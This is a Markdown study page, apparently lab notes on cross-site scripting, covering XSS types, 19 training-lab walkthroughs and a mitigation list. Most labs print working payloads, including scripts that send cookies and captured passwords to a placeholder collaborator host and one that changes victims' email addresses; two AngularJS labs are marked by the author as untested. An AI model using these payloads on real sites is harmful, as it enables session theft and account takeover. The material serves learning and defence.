[Home](../README.md) / [All topics](README.md) / Browser attacks

# Cross-site scripting (XSS)

> **In plain words:** An attacker's script runs inside a website that the victim trusts.

Imagine leaving a sticky note on a shop window, and everyone who reads it does what the note says. That's XSS: your note is a script, and the readers are other people's browsers. This page has the most labs, so take breaks!

**On this page:** [So, what is it?](#so-what-is-it) · [Types of XSS](#types-of-xss) · [Impact: why should you care?](#impact-why-should-you-care) · [Labs: what an attacker can do](#labs-what-an-attacker-can-do) · [Labs: between HTML tags](#labs-between-html-tags) · [Labs: inside HTML attributes](#labs-inside-html-attributes) · [Labs: inside JavaScript](#labs-inside-javascript) · [Labs: AngularJS sandbox escapes](#labs-angularjs-sandbox-escapes) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (19)</b></summary>

1. [Steal cookies](#lab-steal-cookies)
2. [Capture passwords](#lab-capture-passwords)
3. [Use XSS to bypass CSRF protection](#lab-use-xss-to-bypass-csrf-protection)
4. [Nothing is encoded](#lab-nothing-is-encoded)
5. [Most tags and attributes blocked](#lab-most-tags-and-attributes-blocked)
6. [Only custom tags allowed](#lab-only-custom-tags-allowed)
7. [Event handlers and href blocked](#lab-event-handlers-and-href-blocked)
8. [Some SVG tags allowed](#lab-some-svg-tags-allowed)
9. [Angle brackets encoded in an attribute](#lab-angle-brackets-encoded-in-an-attribute)
10. [Stored XSS in a link](#lab-stored-xss-in-a-link)
11. [Canonical link tag](#lab-canonical-link-tag)
12. [Event with encoded characters](#lab-event-with-encoded-characters)
13. [Close the script block](#lab-close-the-script-block)
14. [Break out of a string](#lab-break-out-of-a-string)
15. [Quotes escaped, backslash not escaped](#lab-quotes-escaped-backslash-not-escaped)
16. [Some characters blocked](#lab-some-characters-blocked)
17. [Template literal](#lab-template-literal)
18. [Sandbox escape without strings](#lab-sandbox-escape-without-strings)
19. [Sandbox escape and CSP](#lab-sandbox-escape-and-csp)

</details>

## So, what is it?

An attacker gets their own JavaScript into a web page. The victim's browser runs it as if it came from the site.

## Types of XSS

| Type | Where the script comes from | Path |
|---|---|---|
| Stored | Saved on the server, for example in a comment | Every visitor to the page runs it |
| Reflected | Sent in a request and returned straight away | Request → server → response → browser runs it |
| DOM-based | Handled by unsafe JavaScript in the browser | Request → JavaScript reads input → unsafe output → browser runs it |

### Reflected and DOM-based compared

| | Reflected XSS | DOM-based XSS |
|---|---|---|
| Where it happens | On the server | In the browser |
| Payload in the HTML response | Yes | Usually not |
| Seen by server logs or a WAF | Yes | Often not, for example after `#` in a URL |
| Common sources | Request parameters | `location.search`, `location.hash` |
| Detection | Easier | Harder |

DOM-based XSS has its own page: [DOM-based XSS](20-dom-based-xss.md).

## Impact: why should you care?

It looks like a harmless little pop-up. It isn't:

- Stolen data
- Actions performed as the victim
- Account takeover
- Control of the victim's browser session on that site
- Malware delivery
- Defaced pages
- Social engineering
- Redirects to other sites

## Labs: what an attacker can do

Remember the golden question: where does my text land? Ask it before every lab.

### Lab: Steal cookies

**Your goal:** Take over the session of someone who reads the comments.

**The method:** A stored script sends each reader's cookie to you.

**Let's do it, step by step**

1. Post a comment with this payload:

```html
<script>
fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: document.cookie});
</script>
```

2. Poll **Collaborator** and copy the victim's session cookie.
3. Reload the home page, intercept the request and replace your cookie with the stolen one.

**When it doesn't work:** the victim may be logged out, the cookie may be `HttpOnly`, or the session may be tied to an IP address or already expired.

### Lab: Capture passwords

**Your goal:** Collect a username and password.

**The method:** A password manager fills in your fake fields, and the script reads them. It only works if the victim's manager does this.

**Let's do it, step by step**

1. Post this comment:

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```

2. Poll **Collaborator** for the login details.
3. Log in as the victim.

### Lab: Use XSS to bypass CSRF protection

**Your goal:** Change the email address of everyone who reads your comment.

**The method:** The script runs on the site itself, so it can simply read the CSRF token.

**Let's do it, step by step**

1. Log in and confirm that the email form uses a CSRF token.
2. Post this comment:

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post', '/my-account/change-email', true);
  changeReq.send('csrf='+token+'&email=test@test.com');
}
</script>
```

3. Each reader's address changes. An attacker could now request a password reset.

## Labs: between HTML tags

The right payload depends on two things: **where** your text lands in the page, and **what the site does to it** first. So always search for a harmless word and look where it appears.

### Lab: Nothing is encoded

**Your goal:** Show an alert.

**The method:** Your text lands between tags, so you can add a tag of your own.

**Let's do it, step by step**

1. **Reflected version:** put this in the search box. **Stored version:** put it in a comment.

```html
<script>alert(1)</script>
```

2. The alert appears. For the stored version, open the blog post again.

If `script` is blocked, try `<img src=1 onerror=alert(1)>`.

### Lab: Most tags and attributes blocked

**Your goal:** Call `print()` in the victim's browser.

**The method:** Let Intruder find the few tags and events that the filter forgot.

**Let's do it, step by step**

1. Search for `<img src=1 onerror=print()>` and see that it is blocked.
2. Send the request to Intruder and set the search value to `<§§>`.
3. Paste the tag list from the [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet). `body` returns 200.
4. Change the value to `<body%20§§=1>` and paste the event list. `onresize` returns 200.
5. Put this on the exploit server and deliver it. Changing the frame's width triggers the event:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

### Lab: Only custom tags allowed

**Your goal:** Show the victim's cookie in an alert.

**The method:** A made-up tag can still have an event. `#x` in the URL moves the focus to it, which runs the script.

**Let's do it, step by step**

1. This is the tag:

```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>
```

2. Put it in a link on the exploit server and deliver it:

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x';
</script>
```

### Lab: Event handlers and href blocked

**Your goal:** Make a link that runs a script when clicked.

**The method:** An SVG animation sets the link address for you, so you never write `href=` on the link.

**Let's do it, step by step**

1. Use Intruder to find the allowed tags.
2. Take this payload. The words "Click me" invite the user to click:

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

3. URL-encode it and place it in the `search` parameter.

### Lab: Some SVG tags allowed

**Your goal:** Show an alert.

**The method:** The filter forgot an SVG animation event.

**Let's do it, step by step**

1. Test tags with Intruder. `<svg>`, `<animatetransform>`, `<title>` and `<image>` return 200.
2. Test events with `<svg><animatetransform%20§§=1>`. Only `onbegin` returns 200.
3. Open:

```text
https://YOUR-LAB-ID.web-security-academy.net/?search="><svg><animatetransform onbegin=alert(1)>
```

## Labs: inside HTML attributes

If nothing is encoded, close the attribute and the tag: `"><script>alert(document.domain)</script>`

### Lab: Angle brackets encoded in an attribute

**Your goal:** Show an alert without using `<` or `>`.

**The method:** Stay inside the tag and add an event to it.

**Let's do it, step by step**

1. Search for a word and find it inside double quotes in the response.
2. Search for:

```html
"onmouseover="alert(1)
```

3. Move the mouse over the search box.

**Another way:** `" autofocus onfocus=alert(document.domain) x="` needs no mouse. The final `x="` repairs the remaining HTML.

### Lab: Stored XSS in a link

**Your goal:** Run a script when someone clicks your name.

**The method:** The **Website** field becomes a link, and `javascript:` is a kind of address.

**Let's do it, step by step**

1. Post a comment and see that the website is used in `href`.
2. Post another with `javascript:alert(1)` as the website.
3. Click your name above the comment.

### Lab: Canonical link tag

**Your goal:** Run a script from an invisible tag.

**The method:** The URL is copied into the page's canonical link, which tells search engines the main version of a page. You add a keyboard shortcut to it.

**Let's do it, step by step**

1. Open the page with:

```text
/?%27accesskey=%27x%27onclick=%27alert(1)
```

2. Press the shortcut:
   - Windows: `Alt+Shift+X`
   - macOS: `Ctrl+Alt+X`
   - Linux: `Alt+X`

### Lab: Event with encoded characters

**Your goal:** Run a script when someone clicks your name.

**The method:** Inside `onclick`, the browser decodes HTML before running the script. An encoded quote passes the filter and turns into a real one.

**Let's do it, step by step**

1. Post a comment with a website address and find it inside `onclick`.
2. Post another with this website:

```text
http://foo?&apos;-alert(1)-&apos;
```

3. Click your name.

## Labs: inside JavaScript

### Lab: Close the script block

**Your goal:** Show an alert when quotes are escaped.

**The method:** The browser reads HTML before JavaScript, so `</script>` ends the block even inside a string.

**Let's do it, step by step**

1. Search for a word and confirm that it appears inside a `<script>` block.
2. Send `test'payload`. The quote gets a backslash.
3. Send:

```html
</script><script>alert(1)</script>
```

### Lab: Break out of a string

**Your goal:** Show an alert when angle brackets are encoded.

**The method:** Close the string, run your code and keep the rest valid.

**Let's do it, step by step**

1. Confirm that your word appears inside a quoted JavaScript string.
2. Send:

```javascript
'-alert(1)-'
```

**Other forms:** `';alert(1)//` and `'+alert(1)+'`

### Lab: Quotes escaped, backslash not escaped

**Your goal:** Show an alert although quotes are protected.

**The method:** Your own backslash cancels the one that the site adds.

**Let's do it, step by step**

1. Send `test'payload`. The quote becomes `\'`.
2. Send `test\payload`. The backslash is unchanged.
3. Send:

```javascript
\'-alert(1)//
```

### Lab: Some characters blocked

**Your goal:** Show an alert containing `1337`.

**The method:** `throw` passes a value to an error handler without brackets, as in `onerror=alert;throw 1`.

**Let's do it, step by step**

1. Open:

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=5&'},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```

2. Click **Back to blog**.

**What each part does**

- An arrow function holds the `throw`, and an empty comment replaces the blocked space.
- The function is assigned to `toString` on `window`.
- Turning `window` into text runs it.

More: [XSS without parentheses](https://portswigger.net/research/xss-without-parentheses-and-semi-colons).

### Lab: Template literal

**Your goal:** Show an alert when quotes and brackets are all encoded.

**The method:** Text between backticks may contain `${...}`, which JavaScript runs.

**Let's do it, step by step**

1. Confirm that your word appears between backticks.
2. Search for:

```javascript
${alert(1)}
```

## Labs: AngularJS sandbox escapes

Some old AngularJS versions tried to keep template code in a "sandbox". For the simple case without one, see [DOM-based XSS](20-dom-based-xss.md).

### Lab: Sandbox escape without strings

**Your goal:** Show an alert without quotes.

**The method:** Change how AngularJS checks characters, then build the text `x=alert(1)` from character numbers.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Open:

```text
https://YOUR-LAB-ID.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

2. The numbers spell `x=alert(1)`, and the `orderBy` filter runs it.

### Lab: Sandbox escape and CSP

**Your goal:** Show the victim's cookie although CSP is active.

**The method:** AngularJS runs its own events, such as `ng-focus`, so CSP doesn't see an inline script.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Put this on the exploit server and deliver it:

```html
<script>
location='https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
</script>
```

2. `#x` focuses the field, and `orderBy` finds the window object and calls `alert`.

## Mitigation: how do we fix it?

Now protect your own readers:

- Encode output before displaying it.
- Validate input against allowed values.
- Avoid unsafe functions: `innerHTML`, `document.write` and `eval`.
- Use safe ones, such as `textContent`.
- Do not trust `location` or `document.referrer`.
- Use templates that escape automatically.
- Add a [Content Security Policy](21-content-security-policy.md).
- Set `HttpOnly` and `Secure` on cookies.
- Sanitize input on both the server and the client.
- Avoid inline JavaScript.

---

### Before you go

That's a lot of alerts! If you did even five of them, you understand XSS better than most. Next, the same trick without the server.

Previous: [DDL hijacking](18-ddl-hijacking.md) | Next: [DOM-based XSS](20-dom-based-xss.md)
